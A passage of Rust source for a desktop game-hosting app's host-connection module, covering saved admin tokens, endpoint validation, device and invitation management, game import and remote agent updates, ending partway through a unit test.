//! Explicit desktop actions for connecting to and importing from a GameLink
//! host. This module deliberately runs outside the main app mutex so bounded
//! host requests cannot block the desktop's existing transport state updates.
use crate::{bridge, host, hosting::activity_view, profile};
use gamelink_core::{
    history::Entry,
    pure,
    requests::server_fingerprint,
    storage,
    update::{release_is_newer, valid_release_version, APT_MANUAL_REPAIR},
};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::{
    collections::{BTreeMap, BTreeSet},
    path::{Path, PathBuf},
    sync::{
        atomic::{AtomicU64, Ordering},
        Mutex,
    },
    time::{Duration, Instant},
};
use url::Url;

const FILE_NAME: &str = "host-connection.json";
const INVALID_FILE: &str = "Saved host connections are invalid. Restore host-connection.json from a backup or move it out of the configuration folder, then reload.";
static SAVE_CONNECTION: Mutex<()> = Mutex::new(());
const MAX_RESPONSE_BYTES: usize = 1024 * 1024;
const UPDATE_AGENT: &str =
    "Update the GameLink agent on this node to manage access from the desktop app.";
const MANUAL_AGENT_UPDATE: &str =
    "Update the GameLink agent on your server with the setup guide or your package manager.";
const MANUAL_APT_UPDATE: &str =
    "Run sudo apt update && sudo apt upgrade on your server, or enable desktop updates in the setup guide.";
const AGENT_UPDATE_TIMEOUT: Duration = Duration::from_secs(4 * 60);
const AGENT_POLL_INTERVAL: Duration = Duration::from_secs(2);
const AGENT_STATUS_TIMEOUT: u64 = 5;
const AGENT_TIMEOUT_MESSAGE: &str =
    "Timed out waiting for your server to finish updating. This app has not been updated.";
pub const LINKED_SERVER_CHANGED: &str = "The linked server changed. Check for updates again.";

type Result<T> = std::result::Result<T, String>;

#[derive(Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
struct HostSnapshot {
    games: Vec<HostGame>,
    refreshed_at: String,
}

#[derive(Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
struct HostGame {
    id: String,
    name: String,
    #[serde(rename = "type")]
    game_type: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    proto: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    port: Option<u16>,
    disabled: bool,
    approved_devices: usize,
    state: String,
    detail: String,
    server_fingerprint: Option<String>,
    #[serde(skip_deserializing)]
    legacy_agent: bool,
    #[serde(rename = "serverPublicKey", skip_serializing)]
    legacy_server_key: Option<String>,
    #[serde(default)]
    can_copy_invitation: bool,
    #[serde(default)]
    pending: Vec<PendingDevice>,
    /// Whether this agent can change devices and invitations for the desktop.
    #[serde(default)]
    manageable: bool,
    /// Missing from older agents and from nodes with too many to list.
    #[serde(default)]
    devices: Option<Vec<LinkedDevice>>,
    #[serde(default)]
    expires_at: Option<String>,
}

#[derive(Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
struct LinkedDevice {
    public_key: String,
    label: String,
    last_connected: Option<String>,
}

#[derive(Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
struct PendingDevice {
    id: u64,
    public_key: String,
    last_seen: String,
}

fn has_legacy_games(raw: &Value) -> bool {
    // Current agents include the field even when a game has no readable keys.
    raw["games"].as_array().is_some_and(|games| {
        games
            .iter()
            .any(|game| game.get("serverFingerprint").is_none())
    })
}

fn project_snapshot(raw: Value) -> Result<Value> {
    let legacy_agent = has_legacy_games(&raw);
    let mut snapshot: HostSnapshot =
        serde_json::from_value(raw).map_err(|_| "host returned an invalid status")?;
    for game in &mut snapshot.games {
        game.legacy_agent = legacy_agent;
        if game.server_fingerprint.is_none() {
            game.server_fingerprint = game.legacy_server_key.as_deref().map(server_fingerprint);
        }
    }
    serde_json::to_value(snapshot).map_err(|_| "could not encode host status".into())
}

// The node's admin listener serves one request at a time and a Refresh can
// take up to 95 s. While this app runs one, People keeps polling status, so
// answer from the last status of that endpoint or report that it is refreshing.
#[derive(Default)]
struct Endpoint {
    refreshing: usize,
    last: Option<Value>,
}
static ENDPOINTS: Mutex<BTreeMap<String, Endpoint>> = Mutex::new(BTreeMap::new());

fn endpoints() -> std::sync::MutexGuard<'static, BTreeMap<String, Endpoint>> {
    ENDPOINTS.lock().unwrap_or_else(|e| e.into_inner())
}

fn request_snapshot(
    saved: &SavedConnection,
    verb: &str,
    path: &str,
    body: Value,
    timeout_seconds: u64,
) -> Result<Value> {
    let value = host_request(saved, verb, path, body, timeout_seconds)
        .map_err(|error| error.plain())
        .and_then(project_snapshot)?;
    endpoints().entry(saved.endpoint.clone()).or_default().last = Some(value.clone());
    Ok(value)
}

fn status(saved: &SavedConnection) -> Result<Value> {
    if let Some(entry) = endpoints()
        .get(&saved.endpoint)
        .filter(|entry| entry.refreshing > 0)
    {
        return Ok(entry
            .last
            .clone()
            .unwrap_or_else(|| json!({"games":[],"refreshedAt":"","refreshing":true})));
    }
    request_snapshot(saved, "GET", "/v1/host/status", Value::Null, 5)
}

struct Refreshing<'a>(&'a str);
impl<'a> Refreshing<'a> {
    fn begin(endpoint: &'a str) -> Self {
        endpoints().entry(endpoint.into()).or_default().refreshing += 1;
        Self(endpoint)
    }
}
impl Drop for Refreshing<'_> {
    fn drop(&mut self) {
        if let Some(entry) = endpoints().get_mut(self.0) {
            entry.refreshing -= 1;
        }
    }
}

fn refresh(saved: &SavedConnection) -> Result<Value> {
    let _busy = Refreshing::begin(&saved.endpoint);
    request_snapshot(saved, "POST", "/v1/host/refresh", json!({}), 95)
}

#[derive(Clone, Debug, Default, Deserialize, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
struct SavedConnection {
    endpoint: String,
    token: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    name: String,
    #[serde(default)]
    generation: String,
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
struct ConnectionView {
    endpoint: String,
    configured: bool,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    saved_hosts: Vec<HostView>,
}

#[derive(Serialize)]
struct HostView {
    endpoint: String,
    name: String,
}

impl ConnectionView {
    fn from_saved(connections: &[SavedConnection]) -> Self {
        let mut seen = BTreeSet::new();
        let saved_hosts = connections
            .iter()
            .filter(|saved| seen.insert(&saved.endpoint))
            .map(|saved| HostView {
                endpoint: saved.endpoint.clone(),
                name: saved.name.clone(),
            })
            .collect();
        Self {
            endpoint: connections
                .first()
                .map(|saved| saved.endpoint.clone())
                .unwrap_or_default(),
            configured: !connections.is_empty(),
            saved_hosts,
        }
    }
}

pub fn call(request: Value) -> Result<Value> {
    call_in(request, &profile::config_dir()?)
}

pub(crate) fn call_in(request: Value, dir: &Path) -> Result<Value> {
    match request["method"].as_str().unwrap_or("") {
        "hostConnection" => Ok(json!(ConnectionView::from_saved(&read_connections(dir)?))),
        "configureHost" => Ok(json!(ConnectionView::from_saved(&configure(
            dir,
            request["endpoint"].as_str().unwrap_or(""),
            request["token"].as_str().unwrap_or(""),
        )?))),
        "removeHost" => Ok(json!(ConnectionView::from_saved(&remove(
            dir,
            request["endpoint"].as_str().unwrap_or(""),
        )?))),
        "hostStatus" => match read_connections(dir)?.first() {
            Some(saved) => status(saved),
            None => Ok(json!({"games":[],"refreshedAt":""})),
        },
        "refreshHost" => refresh(&read_configured(dir)?),
        "approveLinkedRequest" | "dismissLinkedRequest" => {
            let path = if request["method"] == "approveLinkedRequest" {
                "/v2/host/requests/approve"
            } else {
                "/v2/host/requests/dismiss"
            };
            game_request(&game_connection(dir)?, path, json!({
                "gameId":request["id"],"serverFingerprint":request["serverFingerprint"],
                "requestId":request["requestId"],"publicKey":request["publicKey"],"label":request["label"]
            }))
            .map(|_| Value::Null)
        }
        "revokeLinkedDevice" | "renameLinkedDevice" => {
            let path = if request["method"] == "revokeLinkedDevice" {
                "/v2/host/devices/revoke"
            } else {
                "/v2/host/devices/rename"
            };
            game_request(
                &game_connection(dir)?,
                path,
                json!({
                    "gameId":request["id"],"serverFingerprint":request["serverFingerprint"],
                    "publicKey":request["publicKey"],"label":request["label"]
                }),
            )
            .map(|_| Value::Null)
        }
        "replaceLinkedInvitation" => game_request(
            &game_connection(dir)?,
            "/v2/host/invitation/replace",
            json!({
                "gameId":request["id"],"serverFingerprint":request["serverFingerprint"],
                "expiresInHours":request["expiresInHours"]
            }),
        )
        .map(|_| Value::Null),
        "linkedActivity" => match read_connections(dir)?.first() {
            Some(saved) => activity(saved),
            None => Ok(Value::Null),
        },
        "importHostGame" => import_game(
            &game_connection(dir)?,
            request["gameID"].as_str().unwrap_or(""),
            &request["serverFingerprint"],
            &request["replace"],
        ),
        _ => Err("unknown host command".into()),
    }
}

/// What the node recorded about its games. Null if this agent does not record
/// it, or is busy with a Refresh and would keep the request waiting.
fn activity(saved: &SavedConnection) -> Result<Value> {
    let busy = endpoints()
        .get(&saved.endpoint)
        .is_some_and(|entry| entry.refreshing > 0);
    if busy {
        return Ok(Value::Null);
    }
    match host_request(saved, "GET", "/v2/host/activity", Value::Null, 5) {
        // A newer agent may record kinds that this version cannot describe.
        Ok(raw) => Ok(raw["activity"]
            .as_array()
            .into_iter()
            .flatten()
            .take(100)
            .filter_map(|entry| Entry::deserialize(entry).ok())
            .map(|entry| activity_view(&entry))
            .collect()),
        Err(error) if error.status() == Some("404") => Ok(Value::Null),
        Err(error) => Err(error.plain()),
    }
}

fn file_path(dir: &Path) -> PathBuf {
    dir.join(FILE_NAME)
}

fn read_connections(dir: &Path) -> Result<Vec<SavedConnection>> {
    let Some(bytes) = profile::read_optional(dir, FILE_NAME)? else {
        return Ok(Vec::new());
    };
    let document: Value = serde_json::from_slice(&bytes).map_err(|_| INVALID_FILE)?;
    let connections: Vec<SavedConnection> = match document {
        Value::Object(_) => vec![serde_json::from_slice(&bytes).map_err(|_| INVALID_FILE)?],
        Value::Array(entries) if entries.iter().all(Value::is_object) => {
            serde_json::from_slice(&bytes).map_err(|_| INVALID_FILE)?
        }
        _ => return Err(INVALID_FILE.into()),
    };
    for saved in &connections {
        let endpoint = validate_endpoint(&saved.endpoint).map_err(|_| INVALID_FILE)?;
        if endpoint != saved.endpoint || saved.token.is_empty() {
            return Err(INVALID_FILE.into());
        }
    }
    Ok(connections)
}

fn read_configured(dir: &Path) -> Result<SavedConnection> {
    read_connections(dir)?
        .into_iter()
        .next()
        .ok_or_else(|| "configure a host connection first".into())
}

fn game_connection(dir: &Path) -> Result<SavedConnection> {
    let saved = read_configured(dir)?;
    let cache = endpoints();
    // A caller-supplied fingerprint does not establish agent compatibility.
    let games = cache
        .get(&saved.endpoint)
        .and_then(|entry| entry.last.as_ref())
        .and_then(|snapshot| snapshot["games"].as_array())
        .filter(|games| !games.is_empty())
        .ok_or("Refresh the linked games before managing access.")?;
    if games.iter().any(|game| game["legacyAgent"] == true) {
        return Err(UPDATE_AGENT.into());
    }
    Ok(saved)
}

fn configure(dir: &Path, endpoint: &str, token: &str) -> Result<Vec<SavedConnection>> {
    let endpoint = validate_endpoint(endpoint)?;
    let _save = SAVE_CONNECTION.lock().unwrap_or_else(|e| e.into_inner());
    let mut current = read_connections(dir)?;
    for saved in &current {
        storage::unseal(&saved.token).map_err(|_| INVALID_FILE)?;
    }
    let index = current.iter().position(|saved| saved.endpoint == endpoint);
    let token = token.trim();
    let sealed = if token.is_empty() {
        let saved = index
            .map(|index| &current[index])
            .ok_or("enter an administrator token for this host")?;
        saved.token.clone()
    } else {
        storage::seal(token).map_err(|_| "could not protect the administrator token")?
    };
    let mut generation = [0u8; 16];
    rustls::crypto::ring::default_provider()
        .secure_random
        .fill(&mut generation)
        .map_err(|_| "could not generate a host connection ID")?;
    let saved = SavedConnection {
        endpoint,
        token: sealed,
        name: index
            .map(|index| current[index].name.clone())
            .unwrap_or_default(),
        generation: generation
            .iter()
            .map(|byte| format!("{byte:02x}"))
            .collect(),
    };
    if let Some(index) = index {
        current.remove(index);
    }
    current.insert(0, saved);
    write_connections(dir, &current)?;
    Ok(current)
}

fn write_connections(dir: &Path, connections: &[SavedConnection]) -> Result<()> {
    let data = if let [only] = connections {
        serde_json::to_vec(only)
    } else {
        serde_json::to_vec(connections)
    }
    .map_err(|_| "could not save the host connection")?;
    storage::write_atomic(&file_path(dir), &data)
        .map_err(|_| "could not save the host connection".into())
}

/// Forgets a host and its token on this device. The server is not contacted.
fn remove(dir: &Path, endpoint: &str) -> Result<Vec<SavedConnection>> {
    let _save = SAVE_CONNECTION.lock().unwrap_or_else(|e| e.into_inner());
    let mut current = read_connections(dir)?;
    let saved = current.len();
    current.retain(|saved| saved.endpoint != endpoint);
    if current.len() == saved {
        return Err("That host is no longer saved".into());
    }
    write_connections(dir, &current)?;
    // A running Refresh still owns its entry and only loses the snapshot.
    if let Some(entry) = endpoints().get_mut(endpoint) {
        entry.last = None;
    }
    Ok(current)
}

pub(crate) fn validate_endpoint(raw: &str) -> Result<String> {
    let raw = raw.trim();
    let mut url = Url::parse(raw)
        .map_err(|_| "enter a valid HTTPS host endpoint (or a loopback HTTP endpoint)")?;
    let authority = raw
        .split_once("://")
        .map(|(_, rest)| rest.split(['/', '?', '#']).next().unwrap_or(""))
        .unwrap_or("");
    if authority.contains('@')
        || !url.username().is_empty()
        || url.password().is_some()
        || url.query().is_some()
        || url.fragment().is_some()
    {
        return Err("enter a valid HTTPS host endpoint (or a loopback HTTP endpoint)".into());
    }
    match url.scheme() {
        "https" => (),
        "http" => {
            let loopback = match url.host() {
                Some(url::Host::Ipv4(ip)) => ip.is_loopback(),
                Some(url::Host::Ipv6(ip)) => ip.is_loopback(),
                _ => false,
            };
            if !loopback {
                return Err(
                    "enter a valid HTTPS host endpoint (or a loopback HTTP endpoint)".into(),
                );
            }
        }
        _ => return Err("enter a valid HTTPS host endpoint (or a loopback HTTP endpoint)".into()),
    }
    let path = url.path().trim_end_matches('/').to_owned();
    url.set_path(&path);
    Ok(url.to_string().trim_end_matches('/').to_owned())
}

/// A failed request. `transport` is the bridge's fixed text, which callers
/// match on. `detail` is the agent's own message or the kind of failure.
#[derive(Debug)]
struct RequestError {
    transport: String,
    detail: Option<String>,
}

impl From<&str> for RequestError {
    fn from(error: &str) -> Self {
        let (transport, detail) = match error.split_once('\n') {
            Some((transport, detail)) => (transport, Some(detail.to_owned())),
            None => (error, None),
        };
        Self {
            transport: transport.to_owned(),
            detail,
        }
    }
}

impl RequestError {
    fn status(&self) -> Option<&str> {
        self.transport
            .strip_prefix("HTTP transport returned status ")
    }

    fn plain(self) -> String {
        match (self.status(), self.detail.as_deref()) {
            (Some("401" | "403"), _) => "Your server did not accept the administrator token. Paste its current token in Host admin and save the connection.".into(),
            // The agent explains itself, for example why a Refresh failed.
            (Some(_), Some(message)) => message.into(),
            (Some("404"), None) => "No GameLink agent answered at this address. Check the host endpoint in Host admin.".into(),
            (Some(status), None) => format!("Your server returned an error (HTTP {status}). Check that the GameLink agent is running on it."),
            (None, kind) if self.transport == "HTTP transport request failed" => match kind {
                Some("tls") => "Could not make a secure connection to your server. Check the address and the server's HTTPS certificate.",
                Some("timeout") => "Your server did not answer in time. Check that it is running, then try again.",
                _ => "Could not reach your server. Check the address, your internet connection and that the GameLink agent is running.",
            }
            .into(),
            (None, _) if self.transport.starts_with("HTTP transport response") => {
                "Your server sent a reply that GameLink could not read. Check that the address belongs to a GameLink agent.".into()
            }
            _ => self.transport,
        }
    }
}

fn host_request(
    saved: &SavedConnection,
    verb: &str,
    path: &str,
    body: Value,
    timeout_seconds: u64,
) -> std::result::Result<Value, RequestError> {
    let token = storage::unseal(&saved.token).map_err(|_| "could not unlock the saved host connection. Restore host-connection.json from a backup for this device, then reload.")?;
    let url = format!("{}{}", saved.endpoint, path);
    bridge::call(json!({
        "method":"http",
        "url":url,
        "verb":verb,
        "token":token,
        "body":body,
        "timeoutSeconds":timeout_seconds,
        "maxBytes":MAX_RESPONSE_BYTES,
        "explain":true
    }))
    .map_err(|error| error.as_str().into())
}

pub enum LinkedAgent {
    Available(LinkedAgentUpdate),
    Manual,
    ManualApt,
    Unreachable,
}

#[derive(Serialize)]
#[serde(
    tag = "kind",
    rename_all = "camelCase",
    rename_all_fields = "camelCase"
)]
pub enum LinkedAgentNotice {
    Available { node_name: String, offer_id: String },
    Manual,
    ManualApt,
    Unreachable,
}

impl LinkedAgent {
    pub fn notice(&self) -> LinkedAgentNotice {
        match self {
            Self::Available(update) => LinkedAgentNotice::Available {
                node_name: update.node_name.clone(),
                offer_id: update.offer_id.clone(),
            },
            Self::Manual => LinkedAgentNotice::Manual,
            Self::ManualApt => LinkedAgentNotice::ManualApt,
            Self::Unreachable => LinkedAgentNotice::Unreachable,
        }
    }
}

#[derive(Clone)]
pub struct LinkedAgentUpdate {
    connection: SavedConnection,
    node_name: String,
    offer_id: String,
    is_apt: bool,
}

#[derive(Debug, Serialize)]
#[serde(tag = "kind", rename_all = "camelCase")]
pub enum LinkedUpdateError {
    Manual { message: &'static str },
    ManualApt { message: &'static str },
    Failed { message: String },
}

impl LinkedUpdateError {
    pub fn failed(message: impl Into<String>) -> Self {
        Self::Failed {
            message: message.into(),
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum AgentUpdateProgress {
    Preparing,
    Installing,
    Restarting,
    CheckingHealth,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct AgentStatus {
    agent_version: Option<String>,
    install_method: Option<String>,
    update: Option<AgentUpdateStatus>,
    #[serde(skip)]
    supports_attempt_ids: bool,
    #[serde(skip)]
    legacy_agent: bool,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct AgentUpdateStatus {
    attempt_id: Option<String>,
    state: AgentUpdateState,
    supported: Option<bool>,
    version: Option<String>,
    reason: Option<String>,
}

#[derive(Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
enum AgentUpdateState {
    Idle,
    Checking,
    Downloading,
    Staged,
    StagingFailed,
    Installing,
    Succeeded,
    RolledBack,
    #[serde(rename = "needs-manual-repair")]
    NeedsManualRepair,
    Failed,
    #[serde(other)]
    Unknown,
}

fn agent_status(saved: &SavedConnection, timeout: u64) -> Result<AgentStatus> {
    let value = host_request(saved, "GET", "/v1/host/status", Value::Null, timeout)
        .map_err(|error| error.transport)?;
    let supports_attempt_ids = value["update"].get("attemptId").is_some();
    let legacy_agent = has_legacy_games(&value);
    let mut status: AgentStatus = serde_json::from_value(value)
        .map_err(|_| "The server returned an invalid agent update status.")?;
    status.supports_attempt_ids = supports_attempt_ids;
    status.legacy_agent = legacy_agent;
    Ok(status)
}

pub fn linked_agent(version: &str) -> Result<Option<LinkedAgent>> {
    linked_agent_in(&profile::config_dir()?, version)
}

fn linked_agent_in(dir: &Path, version: &str) -> Result<Option<LinkedAgent>> {
    let Some(connection) = read_connections(dir)?.into_iter().next() else {
        return Ok(None);
    };
    let status = agent_status(&connection, AGENT_STATUS_TIMEOUT)?;
    let newer = status
        .agent_version
        .as_deref()
        .and_then(|installed| release_is_newer(version, installed));
    if newer == Some(false) {
        return Ok(None);
    }
    if !status.supports_update() {
        return Ok(Some(if status.is_apt() {
            LinkedAgent::ManualApt
        } else {
            LinkedAgent::Manual
        }));
    }
    if newer.is_none() {
        return Ok(Some(LinkedAgent::Unreachable));
    }
    let url = Url::parse(&connection.endpoint).map_err(|_| "invalid linked server endpoint")?;
    let node_name = url
        .host_str()
        .ok_or("invalid linked server hostname")?
        .to_owned();
    Ok(Some(LinkedAgent::Available(LinkedAgentUpdate::new(
        connection,
        node_name,
        status.is_apt(),
    ))))
}

enum AgentPoll {
    Pending(AgentUpdateProgress),
    Succeeded,
}

impl AgentStatus {
    fn is_apt(&self) -> bool {
        self.install_method.as_deref() == Some("apt")
    }

    fn supports_update(&self) -> bool {
        !self.legacy_agent
            && self.supports_attempt_ids
            && self
                .update
                .as_ref()
                .is_some_and(|update| update.supported != Some(false))
    }

    fn outcome(
        &self,
        version: &str,
        attempt_id: &str,
    ) -> std::result::Result<AgentPoll, LinkedUpdateError> {
        use AgentUpdateProgress as Progress;
        use AgentUpdateState as Phase;

        let Some(update) = self.update.as_ref().filter(|update| {
            self.supports_update()
                || (update.state == Phase::NeedsManualRepair
                    && update.attempt_id.as_deref() == Some(attempt_id))
        }) else {
            return Err(if self.is_apt() {
                LinkedUpdateError::ManualApt {
                    message: MANUAL_APT_UPDATE,
                }
            } else {
                LinkedUpdateError::Manual {
                    message: MANUAL_AGENT_UPDATE,
                }
            });
        };
        if update.attempt_id.as_deref() != Some(attempt_id) {
            return Ok(AgentPoll::Pending(Progress::Preparing));
        }
        let running_target = self.agent_version.as_deref() == Some(version);
        match update.state {
            Phase::Succeeded if running_target && update.version.as_deref() == Some(version) => {
                Ok(AgentPoll::Succeeded)
            }
            Phase::NeedsManualRepair => Err(LinkedUpdateError::failed(format!(
                "On your server, run {APT_MANUAL_REPAIR}"
            ))),
            Phase::StagingFailed | Phase::RolledBack | Phase::Failed => {
                let message = if update.state == Phase::RolledBack {
                    "The server rolled back the agent update."
                } else {
                    "The server agent update failed."
                };
                let reason = update
                    .reason
                    .as_deref()
                    .filter(|reason| !reason.trim().is_empty());
                Err(LinkedUpdateError::failed(match reason {
                    Some(reason) => format!("{message} {reason}"),
                    None => message.to_owned(),
                }))
            }
            Phase::Installing if !running_target => Ok(AgentPoll::Pending(Progress::Installing)),
            Phase::Installing | Phase::Succeeded => {
                Ok(AgentPoll::Pending(Progress::CheckingHealth))
            }
            _ => Ok(AgentPoll::Pending(Progress::Preparing)),
        }
    }
}

fn request_agent_update(
    saved: &SavedConnection,
    version: &str,
) -> std::result::Result<String, LinkedUpdateError> {
    let response = host_request(
        saved,
        "POST",
        "/v2/host/update",
        json!({ "version": version }),
        AGENT_STATUS_TIMEOUT,
    );
    match response {
        Ok(response) if response["accepted"] == true => response["attemptId"]
            .as_str()
            .filter(|id| !id.is_empty())
            .map(str::to_owned)
            .ok_or(LinkedUpdateError::Manual { message: MANUAL_AGENT_UPDATE }),
        Err(error) if error.status() == Some("404") => {
            Err(LinkedUpdateError::Manual { message: MANUAL_AGENT_UPDATE })
        }
        Err(error) if error.status() == Some("503")
            && agent_status(saved, AGENT_STATUS_TIMEOUT).is_ok_and(|status| status.is_apt() && !status.supports_update()) =>
        {
            Err(LinkedUpdateError::ManualApt { message: MANUAL_APT_UPDATE })
        }
        Err(error) if error.status() == Some("429") => {
            Err(LinkedUpdateError::failed("Try again in a few minutes."))
        }
        Err(error) if error.status() == Some("409") => {
            Err(LinkedUpdateError::failed("An agent update is already running on your server. Try again in a few minutes."))
        }
        _ => Err(LinkedUpdateError::failed("Could not request the agent update on your server. Check the host connection and try again.")),
    }
}

fn restarting(error: &str) -> bool {
    matches!(
        error,
        "HTTP transport request failed"
            | "HTTP transport response exceeded its limit or could not be read"
            | "HTTP transport returned status 502"
            | "HTTP transport returned status 503"
            | "HTTP transport returned status 504"
    )
}

impl LinkedAgentUpdate {
    fn new(connection: SavedConnection, node_name: String, is_apt: bool) -> Self {
        // The updater stores this issued ID alongside the verified release and this connection.
        static NEXT_OFFER_ID: AtomicU64 = AtomicU64::new(1);
        Self {
            connection,
            node_name,
            offer_id: NEXT_OFFER_ID.fetch_add(1, Ordering::Relaxed).to_string(),
            is_apt,
        }
    }

    pub fn run(
        &self,
        version: &str,
        offer_id: &str,
        progress: impl FnMut(AgentUpdateProgress),
    ) -> std::result::Result<(), LinkedUpdateError> {
        let dir = profile::config_dir().map_err(LinkedUpdateError::failed)?;
        self.run_in(&dir, version, offer_id, progress)
    }

    pub fn verify_offer(&self, offer_id: &str) -> std::result::Result<(), &'static str> {
        let dir = profile::config_dir().map_err(|_| LINKED_SERVER_CHANGED)?;
        self.verify_offer_in(&dir, offer_id)
    }

    fn verify_offer_in(&self, dir: &Path, offer_id: &str) -> std::result::Result<(), &'static str> {
        if self.offer_id != offer_id {
            return Err(LINKED_SERVER_CHANGED);
        }
        self.verify_connection(dir)
    }

    fn verify_connection(&self, dir: &Path) -> std::result::Result<(), &'static str> {
        if read_configured(dir).as_ref() == Ok(&self.connection) {
            Ok(())
        } else {
            Err(LINKED_SERVER_CHANGED)
        }
    }

    fn run_in(
        &self,
        dir: &Path,
        version: &str,
        offer_id: &str,
        progress: impl FnMut(AgentUpdateProgress),
    ) -> std::result::Result<(), LinkedUpdateError> {
        self.verify_offer_in(dir, offer_id)
            .map_err(LinkedUpdateError::failed)?;
        self.run_update(
            dir,
            version,
            AGENT_UPDATE_TIMEOUT,
            AGENT_POLL_INTERVAL,
            progress,
        )
    }

    fn run_update(
        &self,
        dir: &Path,
        version: &str,
        timeout: Duration,
        poll_interval: Duration,
        mut progress: impl FnMut(AgentUpdateProgress),
    ) -> std::result::Result<(), LinkedUpdateError> {
        if !valid_release_version(version) {
            return Err(LinkedUpdateError::failed("Invalid agent release version."));
        }

        let attempt_id = request_agent_update(&self.connection, version)?;
        let started = Instant::now();
        let mut last_progress = AgentUpdateProgress::Preparing;
        let mut unreachable = false;
        progress(last_progress);
        loop {
            let remaining = timeout.saturating_sub(started.elapsed());
            if remaining.is_zero() {
                break;
            }
            self.verify_connection(dir)
                .map_err(LinkedUpdateError::failed)?;
            let request_timeout = (remaining.as_secs() + u64::from(remaining.subsec_nanos() > 0))
                .min(AGENT_STATUS_TIMEOUT);
            let status = agent_status(&self.connection, request_timeout);
            unreachable = status.as_ref().is_err_and(|error| restarting(error));
            if started.elapsed() >= timeout {
                break;
            }
            let phase = match status {
                Ok(status) => match status.outcome(version, &attempt_id)? {
                    AgentPoll::Succeeded => {
                        return self
                            .verify_connection(dir)
                            .map_err(LinkedUpdateError::failed);
                    }
                    AgentPoll::Pending(phase) => phase,
                },
                Err(_) if unreachable => AgentUpdateProgress::Restarting,
                Err(_) => {
                    return Err(LinkedUpdateError::failed(
                        "Could not read the agent update status from your server.",
                    ))
                }
            };
            if phase != last_progress {
                progress(phase);
                last_progress = phase;
            }
            std::thread::sleep(poll_interval.min(timeout.saturating_sub(started.elapsed())));
        }
        if self.is_apt && unreachable {
            return Err(LinkedUpdateError::failed(format!(
                "The server didn't come back after the update. If GameLink's agent is stopped, repair it on the server: {APT_MANUAL_REPAIR}"
            )));
        }
        Err(LinkedUpdateError::failed(AGENT_TIMEOUT_MESSAGE))
    }
}

fn game_request(saved: &SavedConnection, path: &str, body: Value) -> Result<Value> {
    host_request(saved, "POST", path, body, 15).map_err(|error| {
        if error.status() == Some("404") {
            UPDATE_AGENT.into()
        } else {
            error.plain()
        }
    })
}

pub fn invitation(request: &Value) -> Result<String> {
    invitation_from(request, &profile::config_dir()?)
}

fn invitation_from(request: &Value, dir: &Path) -> Result<String> {
    let saved = game_connection(dir)?;
    let game_type = endpoints()
        .get(&saved.endpoint)
        .and_then(|entry| entry.last.as_ref())
        .and_then(|snapshot| {
            snapshot["games"].as_array()?.iter().find(|game| {
                game["id"] == request["id"]
                    && game["serverFingerprint"] == request["serverFingerprint"]
            })
        })
        .map(|game| game["type"].clone())
        .ok_or("Refresh the linked games before copying an invitation.")?;
    let result = game_request(
        &saved,
        "/v2/host/invitation",
        json!({
            "gameId":request["id"],"serverFingerprint":request["serverFingerprint"]
        }),
    )?;
    copyable_invitation(invitation_text(&result)?, &game_type)
}

/// The user pastes this to friends as their own words, so it must be an
/// invitation for the chosen game and nothing else.
fn copyable_invitation(text: &str, game_type: &Value) -> Result<String> {
    let invite = pure::dispatch("invite.decode", json!({"text":text})).map_err(|_| {
        "Your server returned something that is not a GameLink invitation. Nothing was copied."
    })?;
    if invite["game"] != *game_type {
        return Err(
            "Your server returned an invitation for a different game. Nothing was copied.".into(),
        );
    }
    // Decoding ignores white space, which could hide a second line.
    Ok(text.split_whitespace().collect())
}

fn invitation_text(result: &Value) -> Result<&str> {
    result["invitation"]
        .as_str()
        .filter(|s| !s.is_empty() && s.len() <= MAX_RESPONSE_BYTES)
        .ok_or_else(|| "host returned an invalid invitation".into())
}

fn import_game(
    saved: &SavedConnection,
    game_id: &str,
    fingerprint: &Value,
    replace: &Value,
) -> Result<Value> {
    if game_id.is_empty() || game_id.len() > 128 {
        return Err("select a game to import".into());
    }
    let identity = host::call(json!({"method":"identity"}))?;
    let public_key = identity["publicKey"]
        .as_str()
        .filter(|key| !key.is_empty())
        .ok_or("could not read this device's public key")?;
    let result = game_request(
        saved,
        "/v2/host/import",
        json!({"gameId":game_id,"serverFingerprint":fingerprint,"publicKey":public_key}),
    )?;
    let invitation = invitation_text(&result)?;
    // Keep the invitation inside the Rust native host. Only the imported
    // ServerView crosses the UI boundary.
    host::call(json!({
        "method":"importInvite","text":invitation,"localPort":0,"replace":replace.as_str().unwrap_or("")
    }))
}

#[cfg(test)]
mod tests {
    fn configure(dir: &Path, endpoint: &str, token: &str) -> Result<SavedConnection> {
        super::configure(dir, endpoint, token).map(|mut saved| saved.remove(0))
    }
    use super::*;

    #[test]
    fn reopens_both_legacy_host_formats_without_rewriting_and_switches_with_saved_tokens() {
        let dir = tempfile::tempdir().unwrap();
        let first = "https://first.example";
        let second = "https://second.example/agent";
        let token_a = storage::seal("fixture-token-a").unwrap();
        let token_b = storage::seal("fixture-token-b").unwrap();
        let a = json!({"endpoint":first,"token":token_a});
        let b = json!({"endpoint":second,"name":"Wings 4","token":token_b});
        let path = file_path(dir.path());

        for (saved, endpoints) in [
            (a.clone(), json!([{"endpoint":first,"name":""}])),
            (
                json!([a, b]),
                json!([{"endpoint":first,"name":""},{"endpoint":second,"name":"Wings 4"}]),
            ),
        ] {
            let bytes = serde_json::to_vec(&saved).unwrap();
            storage::write_atomic(&path, &bytes).unwrap();
            for _ in 0..2 {
                let view = call_in(json!({"method":"hostConnection"}), dir.path()).unwrap();
                assert_eq!(
                    view,
                    json!({"endpoint":first,"configured":true,"savedHosts":endpoints})
                );
                assert_eq!(std::fs::read(&path).unwrap(), bytes);
            }
        }

        for endpoint in [second, second, first] {
            let view = call_in(
                json!({"method":"configureHost","endpoint":endpoint}),
                dir.path(),
